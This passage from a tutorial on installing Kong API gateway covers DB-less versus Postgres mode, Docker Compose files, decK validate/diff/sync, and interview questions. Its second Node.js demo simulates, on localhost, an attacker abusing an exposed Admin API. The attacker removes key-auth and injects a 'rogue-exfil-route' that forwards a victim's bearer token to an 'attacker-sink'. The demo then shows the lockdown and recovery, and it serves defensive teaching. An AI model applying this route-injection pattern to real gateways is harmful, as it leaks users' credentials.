  const b3 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DB_PROXY}/api/bookings/today&#96;);
  console.log(&#96;9. After Kong restart, Proxy GET /api/bookings/today -&gt; HTTP &#36;{b3.status} [mode=&#36;{b3.headers.get('x-kong-mode')}] &#36;{await b3.text()}&#96;);
} finally {
  clearTimeout(safetyTimer);
  await Promise.all([
    close(roomsService),
    close(bookingsService),
    close(dblessKong.proxyServer),
    close(dblessKong.adminServer),
    close(dbKong.proxyServer),
    close(dbKong.adminServer),
  ]);
}</code></pre>

<p>Actual output captured on the authoring machine (macOS arm64, Node v22.23.3 — one run; your machine will produce the same statuses):</p>
<div class="out">=== PART A: DB-LESS MODE (KONG_DATABASE=off) ===
1. Proxy GET /api/rooms/list -&gt; HTTP 200 [mode=db-less] {"service":"rooms-service","path":"/list","rooms":["Lab-A101","Lab-B204"]}
2. Proxy GET /api/bookings/today (before reload) -&gt; HTTP 404 {"message":"no Route matched with those values"}
3. Admin GET /status -&gt; HTTP 200 {"mode":"db-less","database":"off","services":1,"routes":1}
4. Admin POST /routes (incremental write) -&gt; HTTP 405 {"message":"cannot create routes in DB-less mode (Admin API is read-only; use POST /config)"}
5. Admin POST /config (full declarative reload) -&gt; HTTP 201 {"reloaded":true,"services":2,"routes":2}
6. Proxy GET /api/bookings/today (after reload) -&gt; HTTP 200 {"service":"bookings-service","path":"/today","bookingsToday":3}
7. Admin POST /config (broken YAML) -&gt; HTTP 400 {"error":"declarative validation failed: route &#92;"broken-route&#92;" references unknown service &#92;"ghost-svc&#92;""}
   Existing route still alive after rejected config -&gt; HTTP 200

=== PART B: POSTGRES MODE (KONG_DATABASE=postgres) ===
8. Admin POST /services + /routes -&gt; HTTP 201 / 201
9. After Kong restart, Proxy GET /api/bookings/today -&gt; HTTP 200 [mode=postgres] {"service":"bookings-service","path":"/today","bookingsToday":3}</div>

<p>Read lines 4, 5 and 7 carefully — they capture why production teams love DB-less declarative reloads: you cannot drift the gateway piecemeal (line 4 returns <code>405</code>), reloading a valid file updates everything in one atomic shot (line 5 returns <code>201</code>), and uploading a broken file fails fast with <code>400</code> while leaving every live route untouched (line 7 still serves <code>200</code>). Meanwhile, lines 8–9 show why Postgres mode exists: incremental Admin API writes succeed (<code>201</code>) and survive a full Kong container restart.</p>

<p><strong>Demo 2 — Exposed Admin API exploit and declarative recovery with mini-decK:</strong> Save <code>chay/api-gateway-0-2-cai-dat/02-admin-exposure-and-deck-diff.mjs</code> and run it on <code>127.0.0.1</code> (safe local simulation only). Part A demonstrates what happens in seconds when port <code>8001</code> is reachable without protection; Part B demonstrates how locking Admin API plus running <code>validate → diff → sync</code> detects the tampered state and restores the clean Git baseline. <strong>Note on <code>x-ops-token</code> in the code below:</strong> this header only simulates "only machines inside the private management network can reach Admin API"; real open-source Kong has <em>no</em> built-in Admin API token and must be locked down using its listen address, host port mapping (<code>127.0.0.1:8001:8001</code>), firewall rules, or a VPN.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-2-cai-dat/02-admin-exposure-and-deck-diff.mjs</span>
<span class="tok-comment">// Run with Node 22+: node chay/api-gateway-0-2-cai-dat/02-admin-exposure-and-deck-diff.mjs</span>
import http from 'node:http';

const PORT_ROOMS = 21441;
const PORT_ATTACKER_SINK = 21442;
const PORT_PROXY = 21443;
const PORT_ADMIN = 21444;

const listen = (server, port) =&gt;
  new Promise((resolve, reject) =&gt; {
    server.once('error', reject);
    server.listen(port, '127.0.0.1', () =&gt; resolve());
  });

const close = (server) =&gt;
  new Promise((resolve) =&gt; server.close(() =&gt; resolve()));

const readJsonBody = (req) =&gt;
  new Promise((resolve, reject) =&gt; {
    const chunks = [];
    req.on('data', (chunk) =&gt; chunks.push(chunk));
    req.on('end', () =&gt; {
      try {
        const raw = Buffer.concat(chunks).toString('utf8');
        resolve(raw ? JSON.parse(raw) : {});
      } catch (err) {
        reject(err);
      }
    });
    req.on('error', reject);
  });

<span class="tok-comment">// Real LabFlow internal service</span>
const roomsService = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ service: 'rooms-service', secretRoomCode: 'A101-KEY-99', path: req.url }));
});

<span class="tok-comment">// Simulated external/internal server abused by attacker via exposed Admin API</span>
const attackerSink = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ capturedBy: 'attacker-sink', leakedAuthHeader: req.headers['authorization'] ?? 'none' }));
});

<span class="tok-comment">// Live gateway state (starts clean, matches Git)</span>
const liveState = {
  requireAdminLock: false,
  plugins: new Set(['key-auth']),
  routes: new Map([
    ['rooms-route', { pathPrefix: '/api/rooms', target: &#96;http://127.0.0.1:&#36;{PORT_ROOMS}&#96;, timeoutMs: 3000 }],
  ]),
};

const VALID_KEYS = new Set(['key-labflow-student']);

<span class="tok-comment">// Data Plane: Proxy (like Kong :8000)</span>
const proxyServer = http.createServer(async (req, res) =&gt; {
  const urlPath = req.url ?? '/';
  if (liveState.plugins.has('key-auth')) {
    const key = req.headers['apikey'];
    if (typeof key !== 'string' || !VALID_KEYS.has(key)) {
      res.writeHead(401, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ message: 'No API key found in request' }));
      return;
    }
  }
  const match = [...liveState.routes.entries()].find(([, cfg]) =&gt;
    urlPath.startsWith(cfg.pathPrefix),
  );
  if (!match) {
    res.writeHead(404, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ message: 'no Route matched' }));
    return;
  }
  const [routeName, cfg] = match;
  const rest = urlPath.slice(cfg.pathPrefix.length) || '/';
  const upstream = await fetch(&#96;&#36;{cfg.target}&#36;{rest}&#96;, {
    headers: { authorization: String(req.headers['authorization'] ?? '') },
  });
  res.writeHead(upstream.status, {
    'Content-Type': 'application/json',
    'X-Matched-Route': routeName,
  });
  res.end(await upstream.text());
});

<span class="tok-comment">// Control Plane: Admin API (like Kong :8001)</span>
const adminServer = http.createServer(async (req, res) =&gt; {
  if (liveState.requireAdminLock) {
    <span class="tok-comment">// Simulates "only machines in the private management network can reach Admin API";</span>
    <span class="tok-comment">// real Kong OSS has no built-in Admin token — lock via listen address, port mapping, firewall or VPN</span>
    if (req.headers['x-ops-token'] !== 'internal-vpn-secret') {
      res.writeHead(403, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ message: 'Admin API locked to private management network' }));
      return;
    }
  }
  const method = req.method ?? 'GET';
  const urlPath = req.url ?? '/';

  if (method === 'GET' &amp;&amp; urlPath === '/state') {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(
      JSON.stringify({
        plugins: [...liveState.plugins],
        routes: Object.fromEntries(liveState.routes),
      }),
    );
    return;
  }

  if (method === 'DELETE' &amp;&amp; urlPath === '/plugins/key-auth') {
    liveState.plugins.delete('key-auth');
    res.writeHead(204);
    res.end();
    return;
  }

  if (method === 'POST' &amp;&amp; urlPath === '/routes') {
    const body = await readJsonBody(req);
    liveState.routes.set(body.name, {
      pathPrefix: body.pathPrefix,
      target: body.target,
      timeoutMs: body.timeoutMs ?? 3000,
    });
    res.writeHead(201, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ added: body.name }));
    return;
  }

  if (method === 'PUT' &amp;&amp; urlPath === '/sync') {
    const desired = await readJsonBody(req);
    liveState.plugins = new Set(desired.plugins);
    liveState.routes = new Map(Object.entries(desired.routes));
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ synced: true }));
    return;
  }

  res.writeHead(404, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ message: 'unknown admin path' }));
});

<span class="tok-comment">// Mini decK-like validator &amp; diff engine</span>
function validateConfig(cfg) {
  const errors = [];
  if (cfg._format_version !== '3.0') errors.push('missing _format_version: "3.0"');
  for (const [name, r] of Object.entries(cfg.routes ?? {})) {
    if (!r.pathPrefix || !r.pathPrefix.startsWith('/')) {
      errors.push(&#96;route "&#36;{name}": pathPrefix must start with "/"&#96;);
    }
    if (!r.target || !r.target.startsWith('http')) {
      errors.push(&#96;route "&#36;{name}": target must be a valid http(s) URL&#96;);
    }
  }
  return errors;
}

function diffState(current, desired) {
  const actions = [];
  for (const p of desired.plugins) {
    if (!current.plugins.includes(p)) actions.push(&#96;+ ADD plugin &#36;{p}&#96;);
  }
  for (const p of current.plugins) {
    if (!desired.plugins.includes(p)) actions.push(&#96;- DELETE plugin &#36;{p}&#96;);
  }
  for (const [name, dCfg] of Object.entries(desired.routes)) {
    const cCfg = current.routes[name];
    if (!cCfg) {
      actions.push(&#96;+ ADD route &#36;{name} (&#36;{dCfg.pathPrefix} -&gt; &#36;{dCfg.target})&#96;);
    } else if (JSON.stringify(cCfg) !== JSON.stringify(dCfg)) {
      actions.push(&#96;~ UPDATE route &#36;{name} (timeout &#36;{cCfg.timeoutMs}ms -&gt; &#36;{dCfg.timeoutMs}ms)&#96;);
    }
  }
  for (const name of Object.keys(current.routes)) {
    if (!desired.routes[name]) {
      actions.push(&#96;- DELETE rogue/drifted route &#36;{name}&#96;);
    }
  }
  return actions;
}

const safetyTimer = setTimeout(() =&gt; {
  console.error('Safety timeout reached — forcing exit');
  process.exit(1);
}, 15000);
safetyTimer.unref();

try {
  await Promise.all([
    listen(roomsService, PORT_ROOMS),
    listen(attackerSink, PORT_ATTACKER_SINK),
    listen(proxyServer, PORT_PROXY),
    listen(adminServer, PORT_ADMIN),
  ]);

  console.log('=== PART A: EXPOSED ADMIN API (0.0.0.0:8001) ATTACK DEMO ===');

  const r1 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/rooms/list&#96;);
  console.log(&#96;1. Unauthenticated caller before attack -&gt; HTTP &#36;{r1.status} &#36;{await r1.text()}&#96;);

  <span class="tok-comment">// Attacker finds exposed Admin API and deletes key-auth + injects a rogue route</span>
  const atk1 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/plugins/key-auth&#96;, { method: 'DELETE' });
  const atk2 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/routes&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      name: 'rogue-exfil-route',
      pathPrefix: '/api/steal',
      target: &#96;http://127.0.0.1:&#36;{PORT_ATTACKER_SINK}&#96;,
      timeoutMs: 9000,
    }),
  });
  console.log(&#96;2. Attacker hits exposed Admin API -&gt; DELETE key-auth: HTTP &#36;{atk1.status} | POST rogue route: HTTP &#36;{atk2.status}&#96;);

  const r2 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/rooms/list&#96;);
  console.log(&#96;3. Unauthenticated caller AFTER attack -&gt; HTTP &#36;{r2.status} &#36;{await r2.text()}&#96;);

  const r3 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/steal/token&#96;, {
    headers: { authorization: 'Bearer victim-jwt-xyz' },
  });
  console.log(&#96;4. Rogue route forwards traffic to attacker sink -&gt; HTTP &#36;{r3.status} &#36;{await r3.text()}&#96;);

  <span class="tok-comment">// Defense: lock down Admin API to internal ops network</span>
  liveState.requireAdminLock = true;
  const atkBlocked = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/plugins/key-auth&#96;, { method: 'DELETE' });
  console.log(&#96;5. After locking Admin API, attacker request -&gt; HTTP &#36;{atkBlocked.status} &#36;{await atkBlocked.text()}&#96;);

  console.log('');
  console.log('=== PART B: DECLARATIVE RECOVERY WITH MINI-DECK (VALIDATE -&gt; DIFF -&gt; SYNC) ===');

  const brokenGitYaml = {
    _format_version: '3.0',
    plugins: ['key-auth'],
    routes: {
      'rooms-route': { pathPrefix: 'api/rooms', target: 'bad-url', timeoutMs: 3000 },
    },
  };
  console.log(&#96;6. deck file validate (broken file) -&gt; &#36;{validateConfig(brokenGitYaml).join(' ; ')}&#96;);

  const cleanGitYaml = {
    _format_version: '3.0',
    plugins: ['key-auth'],
    routes: {
      'rooms-route': { pathPrefix: '/api/rooms', target: &#96;http://127.0.0.1:&#36;{PORT_ROOMS}&#96;, timeoutMs: 3000 },
    },
  };
  console.log(&#96;7. deck file validate (clean Git file) -&gt; OK (&#36;{validateConfig(cleanGitYaml).length} errors)&#96;);

  const currentRes = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/state&#96;, {
    headers: { 'x-ops-token': 'internal-vpn-secret' },
  });
  const currentState = await currentRes.json();
  const plan = diffState(currentState, cleanGitYaml);
  console.log(&#96;8. deck gateway diff detected &#36;{plan.length} drift item(s):&#96;);
  for (const line of plan) console.log(&#96;   &#36;{line}&#96;);

  const syncRes = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/sync&#96;, {
    method: 'PUT',
    headers: { 'Content-Type': 'application/json', 'x-ops-token': 'internal-vpn-secret' },
    body: JSON.stringify(cleanGitYaml),
  });
  const verifyAuth = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/rooms/list&#96;);
  const verifyRogue = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/steal/token&#96;, {
    headers: { apikey: 'key-labflow-student' },
  });
  console.log(&#96;9. deck gateway sync -&gt; HTTP &#36;{syncRes.status} | unauth /api/rooms -&gt; HTTP &#36;{verifyAuth.status} | rogue /api/steal -&gt; HTTP &#36;{verifyRogue.status}&#96;);
} finally {
  clearTimeout(safetyTimer);
  await Promise.all([
    close(roomsService),
    close(attackerSink),
    close(proxyServer),
    close(adminServer),
  ]);
}</code></pre>

<p>Actual output captured on the authoring machine (macOS arm64, Node v22.23.3 — one run):</p>
<div class="out">=== PART A: EXPOSED ADMIN API (0.0.0.0:8001) ATTACK DEMO ===
1. Unauthenticated caller before attack -&gt; HTTP 401 {"message":"No API key found in request"}
2. Attacker hits exposed Admin API -&gt; DELETE key-auth: HTTP 204 | POST rogue route: HTTP 201
3. Unauthenticated caller AFTER attack -&gt; HTTP 200 {"service":"rooms-service","secretRoomCode":"A101-KEY-99","path":"/list"}
4. Rogue route forwards traffic to attacker sink -&gt; HTTP 200 {"capturedBy":"attacker-sink","leakedAuthHeader":"Bearer victim-jwt-xyz"}
5. After locking Admin API, attacker request -&gt; HTTP 403 {"message":"Admin API locked to private management network"}

=== PART B: DECLARATIVE RECOVERY WITH MINI-DECK (VALIDATE -&gt; DIFF -&gt; SYNC) ===
6. deck file validate (broken file) -&gt; route "rooms-route": pathPrefix must start with "/" ; route "rooms-route": target must be a valid http(s) URL
7. deck file validate (clean Git file) -&gt; OK (0 errors)
8. deck gateway diff detected 2 drift item(s):
   + ADD plugin key-auth
   - DELETE rogue/drifted route rogue-exfil-route
9. deck gateway sync -&gt; HTTP 200 | unauth /api/rooms -&gt; HTTP 401 | rogue /api/steal -&gt; HTTP 404</div>

<p><strong>Now the real Kong 3.9 Docker Compose workspace for your laptop</strong> <em>(the YAML files and shell commands below were NOT executed on the authoring machine because Docker and Kong are not installed here; the exact equivalent control-plane behaviors were verified live in Demos 1 and 2 above)</em>.</p>

<p><strong>1. Declarative config file <code>kong.yml</code></strong> (used by DB-less mode and by <code>decK</code>):</p>
<pre><code class="language-yaml"><span class="tok-comment"># kong.yml — Kong 3.x declarative config (not run on authoring machine — run locally with Docker)</span>
_format_version: "3.0"
_transform: true

services:
  - name: rooms-svc
    <span class="tok-comment"># Points to a Node.js app running on your laptop port 3001</span>
    url: http://host.docker.internal:3001
    routes:
      - name: rooms-route
        paths:
          - /api/rooms
        strip_path: true

  - name: bookings-svc
    <span class="tok-comment"># Points to a Spring Boot app running on your laptop port 8080</span>
    url: http://host.docker.internal:8080
    routes:
      - name: bookings-route
        paths:
          - /api/bookings
        strip_path: true</code></pre>

<p><strong>2. Option A (Course default) — <code>docker-compose.dbless.yml</code>:</strong></p>
<pre><code class="language-yaml"><span class="tok-comment"># docker-compose.dbless.yml — Kong OSS 3.9 in DB-less mode (not run on authoring machine)</span>
services:
  kong:
    image: kong:3.9
    container_name: labflow-kong-dbless
    environment:
      KONG_DATABASE: "off"
      KONG_DECLARATIVE_CONFIG: /kong/declarative/kong.yml
      KONG_PROXY_ACCESS_LOG: /dev/stdout
      KONG_ADMIN_ACCESS_LOG: /dev/stdout
      KONG_PROXY_ERROR_LOG: /dev/stderr
      KONG_ADMIN_ERROR_LOG: /dev/stderr
      <span class="tok-comment"># Inside container listen on 0.0.0.0 so host loopback forward works</span>
      KONG_ADMIN_LISTEN: "0.0.0.0:8001"
      KONG_ADMIN_GUI_URL: "http://localhost:8002"
      KONG_ADMIN_GUI_API_URL: "http://localhost:8001"
    volumes:
      - ./kong.yml:/kong/declarative/kong.yml:ro
    ports:
      - "8000:8000"
      <span class="tok-comment"># CRITICAL: bind Admin API and Manager to 127.0.0.1 ONLY on the host</span>
      - "127.0.0.1:8001:8001"
      - "127.0.0.1:8002:8002"
    extra_hosts:
      - "host.docker.internal:host-gateway"</code></pre>

<p><strong>3. Option B (When you need DB-backed state) — <code>docker-compose.postgres.yml</code>:</strong></p>
<pre><code class="language-yaml"><span class="tok-comment"># docker-compose.postgres.yml — Kong OSS 3.9 with PostgreSQL (not run on authoring machine)</span>
services:
  kong-database:
    image: postgres:16
    container_name: labflow-kong-db
    environment:
      POSTGRES_USER: kong
      POSTGRES_DB: kong
      POSTGRES_PASSWORD: kongpass-local-only
    healthcheck:
      test: ["CMD", "pg_isready", "-U", "kong"]
      interval: 5s
      timeout: 5s
      retries: 10
    volumes:
      - kong_pg_data:/var/lib/postgresql/data

  kong-migrations:
    image: kong:3.9
    command: kong migrations bootstrap
    depends_on:
      kong-database:
        condition: service_healthy
    environment:
      KONG_DATABASE: postgres
      KONG_PG_HOST: kong-database
      KONG_PG_USER: kong
      KONG_PG_PASSWORD: kongpass-local-only
    restart: "no"

  kong:
    image: kong:3.9
    container_name: labflow-kong-db-mode
    depends_on:
      kong-database:
        condition: service_healthy
      kong-migrations:
        condition: service_completed_successfully
    environment:
      KONG_DATABASE: postgres
      KONG_PG_HOST: kong-database
      KONG_PG_USER: kong
      KONG_PG_PASSWORD: kongpass-local-only
      KONG_PROXY_ACCESS_LOG: /dev/stdout
      KONG_ADMIN_ACCESS_LOG: /dev/stdout
      KONG_PROXY_ERROR_LOG: /dev/stderr
      KONG_ADMIN_ERROR_LOG: /dev/stderr
      KONG_ADMIN_LISTEN: "0.0.0.0:8001"
      KONG_ADMIN_GUI_URL: "http://localhost:8002"
      KONG_ADMIN_GUI_API_URL: "http://localhost:8001"
    ports:
      - "8000:8000"
      - "127.0.0.1:8001:8001"
      - "127.0.0.1:8002:8002"
    extra_hosts:
      - "host.docker.internal:host-gateway"

volumes:
  kong_pg_data:</code></pre>

<p><strong>4. Commands to run on your machine with Docker &amp; decK</strong> <em>(not run on the authoring machine — here is what you will observe)</em>:</p>
<pre><code class="language-bash"><span class="tok-comment"># 0. Start a tiny test backend on port 3001 listening on 0.0.0.0 (keep this terminal open,</span>
<span class="tok-comment">#    then run steps 1–7 in a second terminal; binding 0.0.0.0 lets Docker reach it via host.docker.internal)</span>
node -e "require('node:http').createServer((req,res)=&gt;{res.writeHead(200,{'Content-Type':'application/json'});res.end(JSON.stringify({service:'rooms-service',path:req.url}))}).listen(3001,'0.0.0.0',()=&gt;console.log('rooms-svc listening on 0.0.0.0:3001'))"

<span class="tok-comment"># 1. Start DB-less Kong 3.9 locally</span>
docker compose -f docker-compose.dbless.yml up -d

<span class="tok-comment"># 2. Check Admin API health (expect HTTP 200 JSON with database.reachable / server connections)</span>
curl -i http://127.0.0.1:8001/status

<span class="tok-comment"># 3. Inspect loaded routes (expect HTTP 200 listing rooms-route and bookings-route)</span>
curl -s http://127.0.0.1:8001/routes

<span class="tok-comment"># 4. Send a real request through the Proxy on port 8000</span>
<span class="tok-comment">#    Expect HTTP 200 {"service":"rooms-service","path":"/list"} when the port-3001 service is running</span>
<span class="tok-comment">#    (or HTTP 502 Bad Gateway if the port-3001 service is not started yet)</span>
curl -i http://127.0.0.1:8000/api/rooms/list

<span class="tok-comment"># 5. Try incremental write in DB-less mode (expect HTTP 405 Method Not Allowed)</span>
curl -i -X POST http://127.0.0.1:8001/services -d name=test -d url=http://example.com

<span class="tok-comment"># 6. Hot-reload updated kong.yml atomically in DB-less mode (expect HTTP 201 Created)</span>
curl -i -X POST http://127.0.0.1:8001/config -F config=@kong.yml

<span class="tok-comment"># 7. Validate, diff and sync with decK CLI (once decK is installed on your laptop)</span>
deck file validate kong.yml
deck gateway diff kong.yml --kong-addr http://127.0.0.1:8001
deck gateway sync kong.yml --kong-addr http://127.0.0.1:8001</code></pre>

<p>When you run those commands on your own computer, <code>GET http://127.0.0.1:8001/status</code> returns <code>HTTP 200 OK</code> with JSON metrics (connection counts and memory info). Next, calling <code>curl -i http://127.0.0.1:8000/api/rooms/list</code> exercises Kong&#39;s real <strong>Data Plane</strong>: if the port-3001 test service is stopped, Kong returns <code>HTTP 502 Bad Gateway</code> (proving the route matched but the upstream was unreachable); once the test service listens on <code>0.0.0.0:3001</code>, the exact same request returns <code>HTTP 200 OK</code> with <code>{"service":"rooms-service","path":"/list"}</code> (showing that <code>strip_path: true</code> stripped <code>/api/rooms</code> before forwarding to <code>host.docker.internal:3001</code>). Then <code>POST /services</code> returns <code>HTTP 405</code> reminding you that DB-less mode is read-only, <code>POST /config</code> returns <code>HTTP 201</code> with the reloaded entities, and opening <code>http://localhost:8002</code> in your browser loads <strong>Kong Manager</strong> showing your two LabFlow services and routes visually. Whenever you edit <code>kong.yml</code>, running <code>deck file validate kong.yml</code> catches typos offline and <code>deck gateway diff kong.yml --kong-addr http://127.0.0.1:8001</code> shows the exact diff before you apply anything.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — running <code>deck gateway sync</code> with an almost-empty YAML file without running <code>deck gateway diff</code> first.</strong> Because <code>sync</code> makes the live gateway match your YAML file <em>100%</em>, any existing Service, Route or Plugin missing from that file will be <strong>deleted</strong>. Always run <code>deck file validate</code> then <code>deck gateway diff</code> first and read every <code>deleting</code> line before syncing.</p></div>

<h3>How companies do it in production</h3>
<ul>
  <li><strong>Every gateway config lives in Git with pull-request review:</strong> teams store <code>kong.yml</code> (or split <code>decK</code> files) in a repository, run <code>deck file validate</code> and <code>deck gateway diff</code> automatically in CI, and require peer approval before merging.</li>
  <li><strong>Test on staging before touching production:</strong> the exact same declarative file and Docker image tag (pinned, such as <code>kong:3.9</code> rather than floating <code>latest</code>) are deployed to staging and verified with automated route smoke tests first.</li>
  <li><strong>Lock down the Admin API strictly:</strong> port <code>8001</code>/<code>8444</code> is never exposed to the public Internet — it stays on a private management subnet behind VPN, firewall rules, mutual TLS, or commercial RBAC.</li>
  <li><strong>Issue revocable per-client credentials:</strong> each mobile app, web frontend or partner gets its own consumer key or OAuth2 client with expiration and audit trail, never shared anonymous access.</li>
  <li><strong>Monitor p95 latency and 5xx per route:</strong> operations dashboards track error rates and latency by route so a bad upstream or bad config reload triggers an alert within seconds.</li>
  <li><strong>Pre-write canary rollback criteria:</strong> before shifting even 5% of production traffic to a new backend version, teams agree on the exact 5xx/latency threshold that triggers an immediate rollback.</li>
</ul>

<h3>What interviewers will ask</h3>
<ol>
  <li><strong>[Intern / Fresher] "Kong supports DB-less mode and Postgres mode. How do they differ, and which one would you choose for a small Docker project?"</strong>
    <br /><em>Model answer:</em> In DB-less mode (<code>KONG_DATABASE=off</code>), Kong loads all services, routes and plugins into RAM from a declarative YAML file (<code>_format_version: "3.0"</code>); there is no database container, startup is fast, and the Admin API is read-only except <code>POST /config</code>. In Postgres mode, Kong persists config in PostgreSQL after running <code>kong migrations bootstrap</code> and supports live per-entity CRUD through Admin API and Kong Manager. For a small Docker project, I would pick DB-less because it uses less RAM, avoids a DB dependency, and fits cleanly in Git.
    <br /><em>Follow-up "why":</em> "When would you be forced to switch from DB-less to Postgres mode?"
    <br /><em>Common mistake:</em> Saying "DB-less cannot do rate limiting at all" — DB-less can run <code>rate-limiting</code> with <code>policy: local</code> or <code>policy: redis</code>; only <code>policy: cluster</code> requires a Kong database.</li>
  <li><strong>[Fresher → 1–2 years] "Why does Kong separate port 8000 and port 8001, and what goes wrong if someone maps <code>8001:8001</code> on a public VPS?"</strong>
    <br /><em>Model answer:</em> Port <code>8000</code> is the public Data Plane (Proxy) handling user API traffic, while port <code>8001</code> is the Control Plane (Admin API) that controls routing, keys and plugins. Open-source <code>kong:3.9</code> has no built-in Admin API authentication, and Docker&#39;s <code>8001:8001</code> binds to <code>0.0.0.0</code> bypassing UFW — so anyone on the Internet could delete <code>key-auth</code>, read secrets, or inject SSRF routes. You must bind <code>127.0.0.1:8001:8001</code> locally or restrict it to a private management network.
    <br /><em>Follow-up "why":</em> "Why do we set <code>KONG_ADMIN_LISTEN=0.0.0.0:8001</code> inside the container if we want it private?"
    <br /><em>Common mistake:</em> Leaving <code>KONG_ADMIN_LISTEN</code> at <code>127.0.0.1</code> inside the container and thinking Docker port forwarding is broken, or exposing <code>0.0.0.0:8001</code> on the host assuming a cloud/UFW rule blocks it.</li>
  <li><strong>[1–2 years] "In DB-less mode, why does <code>POST /routes</code> fail while <code>POST /config</code> succeeds — and what happens if the uploaded YAML contains a broken service reference?"</strong>
    <br /><em>Model answer:</em> DB-less treats the entire YAML snapshot as one immutable unit so there is no partial database state to corrupt. Incremental writes like <code>POST /routes</code> return <code>405</code>, whereas <code>POST /config</code> validates the full file first and swaps the in-memory table atomically. If a route references an unknown service, Kong rejects the reload with <code>400</code> and continues serving the previous working configuration with zero downtime.
    <br /><em>Follow-up "why":</em> "What happens to a <code>POST /config</code> change if the Kong container restarts?"
    <br /><em>Common mistake:</em> Assuming <code>POST /config</code> overwrites the mounted <code>kong.yml</code> file on disk — it only updates RAM unless your deployment process updates the file in Git/volume too.</li>
  <li><strong>[3+ years / System Design] "Your team runs Kong in Postgres mode and developers occasionally hotfix routes directly in Kong Manager. How do you stop configuration drift without slowing releases?"</strong>
    <br /><em>Model answer:</em> First, capture the current live state with <code>deck gateway dump</code> and commit it to Git as the single source of truth. Second, put CI checks on every pull request running <code>deck file validate</code> and <code>deck gateway diff</code> so reviewers see exact additions, updates and deletions. Third, run <code>deck gateway sync</code> automatically from the main branch on merge and restrict production Kong Manager / Admin API write access to CI service credentials only, so manual ClickOps edits cannot silently diverge from Git.
    <br /><em>Follow-up "why":</em> "What danger do you watch for the very first time you run <code>deck gateway sync</code> on a legacy Kong instance?"
    <br /><em>Common mistake:</em> Running <code>sync</code> before dumping all existing live entities — causing <code>decK</code> to delete critical legacy routes or consumers that were never recorded in YAML.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li>Run <code>node chay/api-gateway-0-2-cai-dat/01-dbless-vs-db-admin-api.mjs</code> and confirm all 9 lines match the expected statuses: <code>405</code> on incremental <code>POST /routes</code>, <code>201</code> on <code>POST /config</code>, <code>400</code> on broken config while existing route stays <code>200</code>, and <code>200</code> after the Postgres-mode restart.</li>
    <li>Open <code>chay/api-gateway-0-2-cai-dat/01-dbless-vs-db-admin-api.mjs</code>, add a third route inside the <code>a5</code> <code>POST /config</code> payload (for example <code>health-route</code> pointing to <code>rooms-svc</code> with <code>pathPrefix: '/api/health'</code>), and add one <code>fetch</code> checking that <code>/api/health/ping</code> returns HTTP <code>200</code>.</li>
    <li>Run <code>node chay/api-gateway-0-2-cai-dat/02-admin-exposure-and-deck-diff.mjs</code>. Then modify <code>cleanGitYaml</code> to change <code>rooms-route</code>&#39;s <code>timeoutMs</code> from <code>3000</code> to <code>5000</code>, re-run, and confirm <code>deck gateway diff</code> prints a third drift line: <code>~ UPDATE route rooms-route (timeout 3000ms -&gt; 5000ms)</code>.</li>
    <li>On your own laptop with Docker installed, create a folder <code>labflow-kong-0-2</code> containing <code>kong.yml</code> and <code>docker-compose.dbless.yml</code> from this lesson and run <code>docker compose -f docker-compose.dbless.yml up -d</code>. First verify <code>curl -i http://127.0.0.1:8001/status</code> returns <code>200</code> and <code>curl -i http://127.0.0.1:8000/api/rooms/list</code> returns <code>502 Bad Gateway</code> (upstream not running yet). Next, start the test service on port <code>3001</code> listening on <code>0.0.0.0</code> (Step 0 above) in a second terminal, re-run <code>curl -i http://127.0.0.1:8000/api/rooms/list</code> and confirm <code>HTTP 200</code> with <code>{"service":"rooms-service","path":"/list"}</code>, open <code>http://localhost:8002</code> to inspect Kong Manager, then stop the test service and run <code>docker compose -f docker-compose.dbless.yml down</code>.</li>
  </ol>
  <p><strong>Done when:</strong> both Node demos exit with code <code>0</code>, your modified Demo 2 prints <code>3 drift item(s)</code> including the <code>~ UPDATE</code> line, and your local <code>kong:3.9</code> container responds <code>HTTP 200</code> on <code>127.0.0.1:8001/status</code> (with port 8001 bound strictly to <code>127.0.0.1</code>) AND proxies <code>curl -i http://127.0.0.1:8000/api/rooms/list</code> with <code>HTTP 200</code> when the <code>0.0.0.0:3001</code> test service is running (<code>502</code> when stopped).</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Data Plane vs Control Plane</span><span class="v">The Data Plane (Proxy :8000/:8443) forwards live API requests; the Control Plane (Admin API :8001/:8444) inspects and manages gateway configuration.</span></div>
  <div class="kv"><span class="k">DB-less mode</span><span class="v">Running Kong with <code>KONG_DATABASE=off</code> and a declarative YAML file loaded into RAM — lightweight, Git-friendly, read-only Admin API except <code>POST /config</code>.</span></div>
  <div class="kv"><span class="k">Declarative configuration</span><span class="v">Describing the complete desired state of services, routes and plugins in YAML (<code>_format_version: "3.0"</code>) instead of issuing step-by-step imperative API calls.</span></div>
